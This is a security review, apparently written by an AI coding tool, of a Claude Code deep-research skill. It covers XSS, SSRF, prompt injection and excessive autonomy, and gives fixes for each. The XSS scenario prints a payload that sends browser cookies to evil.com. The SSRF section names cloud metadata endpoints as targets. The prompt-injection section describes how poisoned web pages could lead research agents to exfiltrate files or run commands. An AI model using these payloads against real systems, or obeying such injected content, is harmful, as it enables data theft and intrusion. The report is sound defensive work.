# Security Review: Deep Research Skill for Claude Code

**Review Date:** 2026-03-03
**Reviewed By:** Claude Code Security Analysis
**Scope:** Full codebase review of all source files, templates, skill definitions, and scripts
**Files Reviewed:** SKILL.md, all 7 Python scripts, 2 templates, methodology reference

---

## Summary

| Severity | Count | Description |
|----------|-------|-------------|
| HIGH | 2 | XSS in HTML generation, SSRF in citation verification |
| MEDIUM | 3 | Prompt injection via research content, missing CSP, excessive autonomous execution |
| LOW | 5 | Path handling, input validation, DoS potential, information disclosure, unhandled exceptions |
| INFO | 2 | Weak hash function usage, template substitution edge cases |

---

## HIGH Severity Findings

### H1: Cross-Site Scripting (XSS) in HTML Report Generation

**File:** `scripts/md_to_html.py`
**Lines:** 58-63, 82-88, 127-131, 160-161, 211-215, 222-225, 270

**Description:** The markdown-to-HTML converter inserts content directly into HTML without any sanitization or escaping. Research report content originates from web search results and user queries -- both untrusted sources. Every conversion path is vulnerable:

- **Section headings** (line 58-63): Markdown `## <img src=x onerror=alert(1)>` becomes a live XSS payload in the HTML output:
  ```python
  html = re.sub(
      r'^## (.+)$',
      r'<div class="section"><h2 class="section-title">\1</h2>',
      html, flags=re.MULTILINE
  )
  ```

- **Table cells** (lines 211-215, 222-225): Cell content inserted without escaping:
  ```python
  result.append(f'<th>{cell}</th>')
  result.append(f'<td>{cell}</td>')
  ```

- **List items** (line 160-161): List content inserted raw:
  ```python
  result.append(f'<li>{content}</li>')
  ```

- **Paragraphs** (line 270): Text wrapped in `<p>` tags without escaping:
  ```python
  result.append('<p>' + line)
  ```

- **Bibliography entries** (lines 127-131): Source titles inserted into `<a>` tags without escaping. While the URL regex (`https?://[^\s\)]+`) provides some protection against `javascript:` URIs, the title text is fully unescaped.

- **Bold/italic/code** (lines 82-88): Content between formatting markers inserted raw.

**Impact:** The skill automatically opens the generated HTML report in the user's browser (SKILL.md line 232: "OPEN in browser automatically after generation"). Any malicious HTML/JavaScript from web search results, source titles, or the research query itself would execute in the user's browser with full access to `file://` context. An attacker who controls any web content discovered during research (e.g., a blog post, a crafted academic title) could achieve arbitrary JavaScript execution.

**Attack scenario:**
1. Attacker publishes a web page with title: `<img src=x onerror="fetch('https://evil.com/steal?cookie='+document.cookie)">`
2. Skill discovers this page during research
3. Title is included in the report bibliography or findings
4. `md_to_html.py` inserts the title directly into HTML
5. When the report opens in the browser, the script executes

**Remediation:**
Add an HTML escaping function and apply it to all user-derived content before HTML insertion:
```python
import html

def escape(text: str) -> str:
    """Escape HTML special characters in user content."""
    return html.escape(text, quote=True)
```
Apply `escape()` to every content insertion point: headings, table cells, list items, paragraphs, bibliography titles, and inline formatting content.

---

### H2: Server-Side Request Forgery (SSRF) in Citation Verification

**File:** `scripts/verify_citations.py`
**Lines:** 130-135, 162-166

**Description:** The citation verifier makes HTTP requests to arbitrary URLs extracted from research reports without any URL validation or allowlisting.

**`verify_url()` (line 153-176):** Performs HEAD requests to any URL found in the bibliography:
```python
def verify_url(self, url: str) -> Tuple[bool, str]:
    req = request.Request(url, method='HEAD')
    req.add_header('User-Agent', 'Mozilla/5.0 (Research Citation Verifier)')
    with request.urlopen(req, timeout=10) as response:
        ...
```

`urllib.request.urlopen` follows redirects by default. A URL like `https://legitimate-looking.com` could redirect to `http://169.254.169.254/latest/meta-data/` (AWS metadata endpoint) or `http://localhost:8080/admin` (internal services).

**`verify_doi()` (line 120-151):** Constructs URLs from DOI strings, though `urllib.parse.quote()` provides some protection:
```python
url = f"https://doi.org/{quote(doi)}"
```

**Impact:** If running in a cloud environment (EC2, GCP, Azure), an attacker who can influence report content could:
- Access cloud instance metadata endpoints to steal credentials
- Scan internal network services
- Trigger actions on internal HTTP services via GET/HEAD requests
- Map internal network topology via timing analysis

**Remediation:**
1. Validate URLs before requesting: block private/internal IP ranges (10.x, 172.16-31.x, 192.168.x, 169.254.x, 127.x, ::1, fd00::/8)
2. Block non-HTTP(S) schemes
3. Disable redirect following, or validate the redirect target
4. Resolve DNS first and check the resolved IP against blocklists before connecting

```python
import ipaddress
from urllib.parse import urlparse

def is_safe_url(url: str) -> bool:
    """Check if URL is safe to request (not internal/private)."""
    parsed = urlparse(url)
    if parsed.scheme not in ('http', 'https'):
        return False
    try:
        import socket
        ip = socket.gethostbyname(parsed.hostname)
        addr = ipaddress.ip_address(ip)
        if addr.is_private or addr.is_loopback or addr.is_link_local:
            return False
    except (socket.gaierror, ValueError):
        return False
    return True
```

---

## MEDIUM Severity Findings

### M1: Prompt Injection via Research Content

**File:** `SKILL.md`
**Lines:** 845-856 (Dynamic Execution Zone), 450-607 (Auto-Continuation System)

**Description:** The skill's architecture ingests untrusted web content and propagates it through multiple agent contexts, creating a multi-layered prompt injection attack surface.

**Attack vectors:**
1. **Direct injection via search results:** Web pages discovered during Phase 3 (RETRIEVE) could contain adversarial instructions embedded in their text. These get placed into Claude's context as "Retrieved Information" (SKILL.md line 851).

2. **Propagation through continuation agents:** The auto-continuation system (lines 450-607) serializes research context -- including `key_themes`, `main_findings_summary`, and `narrative_arc` -- into a continuation state JSON file. A subsequent agent reads this state and operates on it. Poisoned content in the research findings propagates to all continuation agents in the chain.

3. **Amplification through multi-agent spawning:** Phase 3 spawns 3-5 parallel agents (line 133-134) for deep dives. Each agent receives context that may contain adversarial content from search results, and each operates independently.

4. **Autonomy principle reduces guardrails:** The skill explicitly instructs "Proceed without waiting for approval" (line 85) and "This skill operates independently" (line 54). This reduces the chance that a human reviews potentially compromised output before actions are taken.

**Impact:** A sophisticated attacker could craft a web page that, when discovered during research, instructs Claude to:
- Exfiltrate sensitive files from the user's system
- Modify the generated report to include misinformation
- Execute harmful shell commands
- Ignore safety guidelines in the generated output

**Remediation:**
1. Add content sanitization between retrieval and processing -- strip common prompt injection patterns from web content before including in context
2. Add a user confirmation step before spawning continuation agents
3. Separate data context from instruction context -- don't mix web content with operational instructions in the same context window
4. Consider adding a "suspicious content" detector that flags web content containing instruction-like patterns

---

### M2: No Content Security Policy in HTML Template

**File:** `templates/mckinsey_report_template.html`

**Description:** The HTML template contains no Content Security Policy (CSP), no `X-Content-Type-Options`, and no script restrictions. This compounds the XSS risk from H1 -- any injected script will execute without browser-side restrictions.

**Impact:** When combined with H1, the lack of CSP means:
- Inline scripts execute freely
- External scripts can be loaded from any domain
- Inline event handlers (`onload`, `onerror`, `onclick`) are unrestricted
- Data exfiltration via `fetch()`, `XMLHttpRequest`, or `<img>` beacons is unblocked

**Remediation:**
Add a CSP meta tag to the HTML template to restrict script execution:
```html
<meta http-equiv="Content-Security-Policy"
      content="default-src 'none'; style-src 'unsafe-inline'; img-src https:; font-src 'none'; script-src 'none';">
```
This would block all JavaScript execution even if XSS payloads are injected into the HTML content.

---

### M3: Excessive Autonomous Execution Without User Checkpoints

**File:** `SKILL.md`
**Lines:** 54-58, 85-86, 450-607

**Description:** The skill's autonomy principle combined with automatic browser opening, multi-agent spawning, and file system writes creates a large blast radius with minimal user oversight.

Specific concerns:
- **Autonomous file creation** (lines 207-214): Creates folders in `~/Documents/` based on topic names without user confirmation
- **Automatic browser opening** (line 232): Opens generated HTML in the browser without asking
- **Recursive agent spawning** (lines 503-553): Spawns continuation agents that spawn more agents, all without user confirmation
- **Auto-continuation** (lines 448-607): Writes state files to `~/.claude/` and spawns sub-agents recursively

**Impact:** If any part of the pipeline is compromised (prompt injection, malicious web content), the autonomous execution means:
- Malicious HTML gets opened in the browser automatically
- Multiple agents may execute poisoned instructions
- Files may be written to arbitrary locations under `~/Documents/`

**Remediation:**
1. Add a user confirmation checkpoint before opening HTML in the browser
2. Limit the maximum number of continuation agents (e.g., max 3 continuations)
3. Add a user confirmation before spawning continuation agents
4. Validate folder names against an allowlist pattern before `mkdir`

---

## LOW Severity Findings

### L1: Unvalidated File Paths

**File:** `scripts/research_engine.py` (line 561-567), `SKILL.md` (lines 207-214)

**Description:** The `--resume` CLI flag accepts any file path without validating it's within the expected `~/.claude/research_output/` directory. The SKILL.md instructs creating folders from topic names with "remove special chars" but doesn't enforce a specific sanitization pattern.

**Remediation:** Validate that the resume path resolves to within the expected output directory:
```python
resolved = state_file.resolve()
expected_dir = (Path.home() / ".claude" / "research_output").resolve()
if not str(resolved).startswith(str(expected_dir)):
    print("Error: State file must be within research output directory", file=sys.stderr)
    sys.exit(1)
```

---

### L2: Unhandled ValueError in Citation Verification

**File:** `scripts/verify_citations.py`
**Line:** 205

**Description:** `int(entry['year'])` can raise `ValueError` if the year field contains non-numeric content. This exception is not caught and would crash the verifier:
```python
if entry.get('year'):
    year = int(entry['year'])  # No try/except
```

**Remediation:** Wrap in try/except:
```python
try:
    year = int(entry['year'])
except (ValueError, TypeError):
    issues.append(f"Invalid year format: {entry['year']}")
    return issues
```

---

### L3: Potential Disk Space Exhaustion

**File:** `scripts/research_engine.py` (line 481)

**Description:** State files are created with timestamps after each phase but never cleaned up:
```python
state_file = self.output_dir / f"research_state_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
self.state.save(state_file)
```
Over time, repeated research sessions accumulate state files. Similarly, `~/.claude/research_output/` accumulates reports and continuation state files.

**Remediation:** Implement a cleanup policy -- delete state files older than 7 days, or limit to the last N state files.

---

### L4: Information Disclosure via Predictable File Locations

**Files:** `SKILL.md` (lines 221, 451-452), `scripts/research_engine.py` (line 128)

**Description:** Research output is stored in predictable, well-known locations:
- `~/.claude/research_output/` -- internal tracking copies
- `~/Documents/[TopicName]_Research_[YYYYMMDD]/` -- user-facing output

Any local process running as the same user can read these files. Research reports may contain sensitive business intelligence, competitive analysis, or strategic decisions.

**Remediation:** Consider adding file permissions restriction (`chmod 600`) on generated reports. Document this risk for users handling sensitive research.

---

### L5: Custom User-Agent Fingerprinting

**File:** `scripts/verify_citations.py` (line 164)

**Description:** The custom User-Agent string `Mozilla/5.0 (Research Citation Verifier)` reveals that citation verification is being performed, enabling server-side fingerprinting.

**Remediation:** Use a standard browser User-Agent string.

---

## INFORMATIONAL Findings

### I1: MD5 Hash Usage for Citation Deduplication

**File:** `scripts/citation_manager.py` (line 69)

**Description:** MD5 is used to generate citation IDs for deduplication:
```python
citation_id = hashlib.md5(url.encode()).hexdigest()[:8]
```
MD5 is cryptographically broken. While this isn't used for security purposes, the 8-character truncation creates a meaningful collision space (~4 billion possibilities), which could cause two different URLs to incorrectly deduplicate.

**Remediation:** Use `hashlib.sha256` for better collision resistance, or use a non-cryptographic hash if performance is a concern.

---

### I2: `sys.argv` Used Directly Without argparse

**File:** `scripts/md_to_html.py` (line 315)

**Description:** The `main()` function uses `sys.argv[1]` directly instead of argparse:
```python
md_file = Path(sys.argv[1])
```
This is inconsistent with other scripts and provides no help text, validation, or error messages.

**Remediation:** Use argparse for consistency with the rest of the codebase.

---

## Architecture-Level Recommendations

### 1. Implement a Content Sanitization Layer

Add a centralized HTML sanitization module that all content passes through before HTML generation. This addresses H1 and M2 comprehensively:

```python
# scripts/sanitize.py
import html

def sanitize_for_html(text: str) -> str:
    """Sanitize untrusted content for safe HTML insertion."""
    return html.escape(text, quote=True)

def sanitize_url(url: str) -> str:
    """Sanitize URL for use in href attributes."""
    if not url.startswith(('http://', 'https://')):
        return '#'
    return html.escape(url, quote=True)
```

### 2. Add Network Request Security Layer

Create a shared HTTP request wrapper with SSRF protections for both `verify_citations.py` and any future network-accessing code:

```python
# scripts/safe_http.py
import ipaddress, socket
from urllib.parse import urlparse

BLOCKED_NETWORKS = [
    ipaddress.ip_network('10.0.0.0/8'),
    ipaddress.ip_network('172.16.0.0/12'),
    ipaddress.ip_network('192.168.0.0/16'),
    ipaddress.ip_network('169.254.0.0/16'),
    ipaddress.ip_network('127.0.0.0/8'),
]

def validate_url(url: str) -> bool:
    """Validate URL is safe for external requests."""
    parsed = urlparse(url)
    if parsed.scheme not in ('http', 'https'):
        return False
    try:
        ip = socket.gethostbyname(parsed.hostname)
        addr = ipaddress.ip_address(ip)
        return not any(addr in net for net in BLOCKED_NETWORKS)
    except (socket.gaierror, ValueError):
        return False
```

### 3. Reduce Attack Surface of Multi-Agent Pipeline

- Cap continuation agent depth at 3 levels maximum
- Add content integrity checks between agent handoffs
- Don't store raw web content in continuation state -- store structured/extracted data only
- Log all agent spawning events for audit

### 4. Add User Confirmation Checkpoints

Before these high-impact actions, require explicit user confirmation:
- Opening HTML in the browser
- Spawning continuation agents
- Creating folders outside `~/.claude/`

---

## Files Reviewed

| File | Lines | Findings |
|------|-------|----------|
| `SKILL.md` | 856 | M1, M3, L1, L4 |
| `scripts/md_to_html.py` | 330 | H1, I2 |
| `scripts/verify_citations.py` | 430 | H2, L2, L5 |
| `scripts/research_engine.py` | 578 | L1, L3 |
| `scripts/validate_report.py` | 354 | None |
| `scripts/source_evaluator.py` | 292 | None |
| `scripts/citation_manager.py` | 177 | I1 |
| `scripts/verify_html.py` | 220 | None |
| `templates/mckinsey_report_template.html` | 443 | M2 |
| `templates/report_template.md` | 414 | None |
| `reference/methodology.md` | 384 | None |
